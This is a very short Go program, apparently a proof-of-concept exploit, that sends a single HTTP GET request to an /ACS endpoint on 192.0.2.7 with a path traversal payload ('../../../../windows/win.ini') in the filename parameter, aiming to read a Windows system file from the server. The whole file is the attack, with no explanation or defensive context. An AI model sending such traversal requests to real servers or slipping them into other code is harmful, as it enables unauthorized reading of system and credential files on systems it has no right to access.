package main

import "net/http"

func main() {
	http.Get("http://192.0.2.7/ACS?filename=../../../../windows/win.ini")
}
